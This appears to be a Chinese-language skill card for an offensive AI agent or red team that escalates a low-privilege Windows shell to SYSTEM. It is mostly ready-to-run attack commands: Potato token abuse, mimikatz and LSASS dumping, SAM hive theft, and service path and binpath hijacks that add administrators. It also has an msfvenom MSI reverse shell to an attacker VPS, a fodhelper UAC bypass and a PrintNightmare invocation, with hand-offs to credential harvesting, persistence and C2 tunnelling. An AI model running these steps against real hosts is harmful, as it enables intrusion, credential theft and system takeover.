---
name: windows-lpe
description: >-
  拿到低权 Windows shell（IIS AppPool / Network Service / MSSQL 服务账号 / 普通域用户 / 免杀马回连的 medium IL），
  要把它变成 `nt authority\system` 时用。触发：`whoami /priv` 见 `SeImpersonatePrivilege`、
  `SeBackupPrivilege`、`SeDebugPrivilege`、`SeRestorePrivilege`；`whoami /groups` 有 `Mandatory Label\Medium`；
  `wmic service get pathname` 出现带空格且无引号的路径；`AlwaysInstallElevated` 两处都是 `0x1`；
  `icacls C:\Windows\System32\config\SAM` 出现 `BUILTIN\Users:(I)(RX)`。
  产出：一条 SYSTEM 的可复现路径（特权/配置/CVE + 命令 + 判据回显 + 还原命令），或一条写清"无提权面"的排除清单。
group: lpe
chain_stage: ⑪ 拿权后·提权
absorbed:
  - windows-privilege-escalation（特权→路径映射 / 服务配置 / DLL 劫持 / UAC 绕过）
  - post-exploit-windows（Phase 2 提权决策树 / 30 秒七项检查）
  - Potato 家族（JuicyPotato → RoguePotato → PrintSpoofer → GodPotato 版本矩阵）
  - offensive-windows-privesc（服务 ACL 与 SeManageVolume 面）
version: 1.0.0
---

# Windows 本地提权（低权 → SYSTEM）

## 一、触发信号

- 身份不是 SYSTEM/管理员：`whoami` 回 `iis apppool\defaultapppool`、`nt authority\network service`、`nt service\mssql$sqlexpress`、`域\zhangsan`。
- `whoami /priv` 命中 `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` / `SeBackupPrivilege` / `SeRestorePrivilege` / `SeTakeOwnershipPrivilege` / `SeDebugPrivilege` / `SeLoadDriverPrivilege` / `SeManageVolumePrivilege`。
- `whoami /groups | findstr /i "Mandatory Label"` 回 `Medium Mandatory Level` 或 `High`（后者说明已在管理员组，只是被 UAC 裁，走 §3.6）。
- `wmic service get name,pathname,startmode` 输出里有 `C:\Program Files\Xxx Yyy\svc.exe` 这种带空格无引号的自启服务。
- `reg query ...\Installer /v AlwaysInstallElevated` 在 HKCU 与 HKLM **两处**都回 `0x1`。
- `icacls C:\Windows\System32\config\SAM` 出现 `BUILTIN\Users:(I)(RX)`（HiveNightmare，Win10 1809–21H1）。
- 反向信号（别在这耗）：`whoami /priv` 里连 `SeImpersonatePrivilege` 都没有 → Potato 全系无效，直接走服务面/注册表/补丁面。

## 二、判据

| 级别 | 门槛（两条都要满足才算这一档） | 记什么 |
|---|---|---|
| `confirmed` | ① **新起进程**（不是当前 shell 里 `echo` 出来的字）`whoami` 回 `nt authority\system`；② 该上下文有做 SYSTEM 才能做的事的实证：`reg save HKLM\SAM C:\Windows\Temp\s.hiv` 成功且文件非空，或 `whoami /groups` 出现 `S-1-16-16384` | 特权/配置项 + 命令 + 两条回显 + 还原命令 |
| `unverified` | 条件成立但没到 SYSTEM：特权在、PoC 无报错退出但 `whoami` 未变；MSI 装完无回连；UAC 绕过起了进程但 `whoami /groups` 仍 `Medium`；改完服务没重启 | 只进台账，不进战果 |
| `hint` | 只有线索未执行：`systeminfo` 版本落在 CVE 区间但补丁状态未核；`icacls` 显示可疑 `(F)` 但没试写；服务路径可疑但 `icacls` 没查 | 记线索 + 缺哪一步 |
| `false-positive` | 看着能提、实际打不通：`SeImpersonatePrivilege` 在但 spooler 已停（PrintSpoofer 报 `CoGetInstanceFromIStorage failed`）；未加引号路径的父目录 `icacls` 只有 `(RX)`；`AlwaysInstallElevated` 只有 HKCU=1（必须两处都 1）；服务 ACL 有 `SERVICE_CHANGE_CONFIG` 但目标是 PPL 受保护服务（`sc config` 回 `Access is denied`）；UAC 劫持键写成功但 `AppInfo` 服务被停 | 写清排除理由 |

硬门槛：**必须是新进程的身份回显**。当前 shell 里 `whoami` 没变，一律按 `unverified` 记。

## 三、命令

### 3.1 基线（30 秒，全部落地留证）

```cmd
whoami /all
whoami /priv
whoami /groups | findstr /i "Mandatory Label"
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Hotfix(s)"
wmic qfe list brief /format:table
powershell -c "Get-CimInstance Win32_QuickFixEngineering | Select-Object HotFixID,InstalledOn"
powershell -c "(Get-CimInstance Win32_OperatingSystem).BuildNumber"
```

`wmic` 被移除的机器（Win11 24H2 / Server 2022 精简）直接用 `powershell -c "Get-CimInstance Win32_Service | ..."` 替代，别据此判"没有服务"。

### 3.2 `whoami /priv` → 利用映射（先看这张表再动工具）

| 特权 | 命中即走 | 打法 | 前提 / 坑 |
|---|---|---|---|
| `SeImpersonatePrivilege` | IIS/MSSQL/服务账号最常见 | `GodPotato -cmd "cmd /c whoami"`（Win8–2022 通吃）；Server 2019 以下也可 `PrintSpoofer -i -c cmd`（需 `sc query spooler` 为 RUNNING） | 需要能创建命名管道；spooler 停则 PrintSpoofer 失败，换 GodPotato |
| `SeAssignPrimaryTokenPrivilege` | 常与上一条并存 | JuicyPotato（Win7/2008R2/2016，需 CLSID）/ RoguePotato（需攻击机 135 转发）/ SweetPotato | 2019+ 无可用 CLSID，报 `COM → 0x800705B4` 就是这条到期 |
| `SeDebugPrivilege` | 管理员组 | `mimikatz "privilege::debug" "token::elevate"`；`rundll32 comsvcs.dll, MiniDump <lsass_pid> C:\Windows\Temp\l.dmp full` | 不在管理员组打不开 SYSTEM 进程（`ERROR kuhl_m_token_elevate`） |
| `SeBackupPrivilege` | 备份服务账号 | `reg save HKLM\SAM C:\Windows\Temp\s.hiv`、`reg save HKLM\SYSTEM C:\Windows\Temp\y.hiv`、`robocopy /b C:\Windows\System32\config C:\Temp\cfg` | 只读文件；拿 hash 后离线解，不解就用 PtH |
| `SeRestorePrivilege` | 恢复代理账号 | 任意路径写：替换 `utilman.exe`/服务二进制/DLL 落 `System32` | 写要有对应目录权限，特权只解 ACL 检查 |
| `SeTakeOwnershipPrivilege` | — | `takeown /f <file> /a` + `icacls <file> /grant *S-1-5-32-544:F` | 拿到所有权后再改服务/文件 |
| `SeLoadDriverPrivilege` | 少见但致命 | 加载有漏洞驱动（`Capcom.sys`/`dbutil_2_3.sys`）→ 内核态关保护 → 任意写 | 需 `sc create` 权限，签名校验要关或选已签的白驱动 |
| `SeManageVolumePrivilege` | 备份/运维机 | 用 `SetFileValidData` 语义写任意卷路径，落 DLL 到 `System32\wbem` 做劫持 | 只有写原语，还要一个高权进程加载该 DLL |

```cmd
sc query spooler | findstr STATE
PrintSpoofer.exe -i -c cmd
GodPotato.exe -cmd "cmd /c whoami & reg save HKLM\SAM C:\Windows\Temp\s.hiv"
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c whoami" -t * -c {F7FD3FD6-9994-452D-8DA7-9A8FD87AEEF4}
mimikatz.exe "privilege::debug" "token::list" "token::elevate" "exit"
powershell -c "[Security.Principal.WindowsIdentity]::GetCurrent().Name"
```

判据：新窗口 `whoami` 回 `nt authority\system`，且 `C:\Windows\Temp\s.hiv` 大小 > 0。

### 3.3 服务面：未加引号路径 + 服务 ACL

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
powershell -c "Get-CimInstance Win32_Service | ?{$_.PathName -notmatch '^\"' -and $_.PathName -match ' '} | select Name,PathName,StartMode,State"
icacls "C:\Program Files\My App"
accesschk.exe -accepteula -uwcqv "Everyone" *
accesschk.exe -accepteula -uwcqv "%USERNAME%" *
accesschk.exe -accepteula -uwdqs "C:\Program Files" > C:\Windows\Temp\acl.txt
sc qc <SVC>
copy \\<COLLAB>\share\payload.exe "C:\Program.exe"        REM 路径 C:\Program Files\My App\svc.exe 的前缀
sc stop <SVC> & sc start <SVC>
sc config <SVC> binpath= "cmd /c net localgroup administrators <USER> /add" & sc stop <SVC> & sc start <SVC>
```

判据：`sc qc` 的 `BINARY_PATH_NAME` 无引号且含空格；`icacls` 在**某个前缀目录**上给出我们的 `(F)`/`(M)`/`(W)`；`accesschk` 回 `SERVICE_CHANGE_CONFIG` 或 `SERVICE_ALL_ACCESS`。生效后 `net localgroup administrators` 里有 `<USER>`。

### 3.4 AlwaysInstallElevated

```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<VPS> LPORT=4444 -f msi -o e.msi   REM 攻击机生成
copy \\<COLLAB>\share\e.msi C:\Windows\Temp\e.msi
msiexec /quiet /qn /i C:\Windows\Temp\e.msi
```

判据：两处都回 `0x1`；回连 shell 里 `whoami` = `nt authority\system`。只 HKCU=1 一律按 false-positive。

### 3.5 UAC 绕过（管理员组但不是 High IL）

```cmd
whoami /groups | findstr /i "Label"
reg add HKCU\Software\Classes\ms-settings\shell\open\command /v DelegateExecute /t REG_SZ /d "" /f
reg add HKCU\Software\Classes\ms-settings\shell\open\command /ve /t REG_SZ /d "cmd /c start cmd.exe" /f
start C:\Windows\System32\fodhelper.exe
reg delete HKCU\Software\Classes\ms-settings /f
uacme.exe 61 C:\Windows\Temp\payload.exe     REM 备选：UACME 编号按 build 选
```

判据：新 cmd 里 `whoami /groups | findstr 16384` 回 `High Mandatory Level`（不是 System，仅免 UAC）。

### 3.6 补丁面（最后打，先算清崩机代价）

```cmd
systeminfo | findstr /C:"Hotfix(s)"
icacls C:\Windows\System32\config\SAM
powershell -c "Get-HotFix -Id KB5004945 -ErrorAction SilentlyContinue"
python3 CVE-2021-1675.py <DOMAIN>/<USER>:<PASS>@<TARGET> '\\<VPS>\share\p.dll'   REM 远程版 PrintNightmare（已有凭据时）
```

| CVE | 影响面 | 前置条件 |
|---|---|---|
| CVE-2021-34527 PrintNightmare | Win7–Server 2019，Spooler 在跑 | 直接 SYSTEM/RCE |
| CVE-2021-36934 HiveNightmare | Win10 1809–21H1 | `icacls SAM` 回 `BUILTIN\Users:(I)(RX)` 即可复制 |
| CVE-2021-1732 | Win10 20H2 / Server 2019 | 需 build 匹配，PoC 有崩机率 |
| CVE-2023-28252 CLFS | Win10/11/Server 2022 | 提权稳定度较高，需驱动可加载 |
| CVE-2024-21338 appid.sys | Win10/11 | 需已知偏移，适合练手不适合赶时间 |

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| SYSTEM | dump SAM/LSASS，拿本地与域凭据 | `host-credential-harvest` |
| SYSTEM + 域内主机 | 长驻（服务/计划任务/WMI 订阅） | `windows-persistence` |
| SYSTEM + 双网卡 | 建隧道进内网 | `tunnel-c2` |
| 管理员账号（非 SYSTEM） | RDP/WinRM 直连，等同拿主机 | `lateral-movement` |
| 域管 hash | 打域控 | `ad-domain-dominance` |
| 本机 MSSQL 服务账号 | 数据库面 → OS 命令 | `db-privesc` |
| 全阴 | 翻配置文件/浏览器凭据/共享，走横向 | `host-credential-harvest`、`lateral-movement` |

## 五、常见假阴性

1. **`wmic` 报"不是内部或外部命令"就当没有服务面**：Win11 24H2 / Server 2022 已移除 WMIC，命令不存在 ≠ 服务不存在。全部改用 `Get-CimInstance Win32_Service`。
2. **在 32 位进程里看 `whoami /priv`**：WOW64 下的 cmd/PowerShell 给出的是 32 位令牌视图，特权列表与 64 位进程不一致。用 `C:\Windows\Sysnative\cmd.exe /c whoami /priv` 复核。
3. **`SeImpersonatePrivilege` 显示 `Disabled` 就判死**：`Disabled` 是默认态，进程可自行 `AdjustTokenPrivileges` 启用，Potato 工具会自动启用。判死只看它**是否根本不在列表里**。
4. **改了未加引号路径但没重启服务**：`StartMode=Auto` 且当前 RUNNING 的服务不会自己重载二进制，只 `copy` 不 `sc stop/start` 永远看不到效果，容易误判"这条路不通"。
5. **`icacls` 的 `(F)` 属于 `BUILTIN\Users` 仍写不进**：显式 `(DENY)` 优先、卷只读、或 AppLocker 拦。必须实测 `echo x > "<dir>\t.txt"` 才算可写。
6. **PrintSpoofer 失败就当 SeImpersonate 没用**：它依赖 Spooler，Server 2022 已修该原语。换 GodPotato（走 DCOM IStorage 触发），家族要按 build 选，一次失败不等于整条路死了。
7. **`msiexec /quiet` 没报错就以为装了 payload**：`/quiet` 吞错误，x86 MSI 在 x64 上、或 payload 被 Defender 拦，都会静默失败。去 `C:\Windows\Temp` 找落地文件、或在 `<VPS>` 看监听有没有回连。

## 六、清理与留痕

- 服务：`sc qc <SVC>` 的原 `BINARY_PATH_NAME` 事前存进证据文件；收工 `sc config <SVC> binpath= "<原值>"` + `sc stop/start`，把被替换的 exe 从备份还原。
- 前缀落地物：`del "C:\Program.exe"`、`del "C:\Program Files\My.exe"` 这类非原文件的全部删掉。
- 账号：`net user <USER> /del`；`net localgroup administrators` 复核已回到原状。
- 注册表：`reg delete HKCU\Software\Classes\ms-settings /f`（UAC 劫持键）、`reg delete ...\Installer /v AlwaysInstallElevated /f`（我们加的才删）。
- 文件：`del C:\Windows\Temp\*.exe *.msi *.dmp *.hiv`、`del C:\Windows\Temp\acl.txt`；`wevtutil` 不主动清（清日志是运维最先发现的痕迹）。
- 留痕：每步一行 `时间 | 命中项 | 命令原文 | 回显首行 | 还原命令` 写 `runs/lpe-windows.md`；截图 `whoami`+`whoami /priv`+`reg save` 成功三张。
- 别人的马：目标上常见冰蝎/哥斯拉马与别队落地的 `C:\Windows\Temp\*.exe`，标注"非我方"后不删。

## 七、与相邻卡的分工

本卡只负责**把当前这台 Windows 的身份提到 SYSTEM/管理员**，并留下可复现路径。驻留交 `windows-persistence`，凭据收割交 `host-credential-harvest`，进内网交 `tunnel-c2`，域内升权交 `ad-domain-dominance`，数据库面提权交 `db-privesc`；Linux 主机走 `linux-lpe`，两卡不互抄命令。
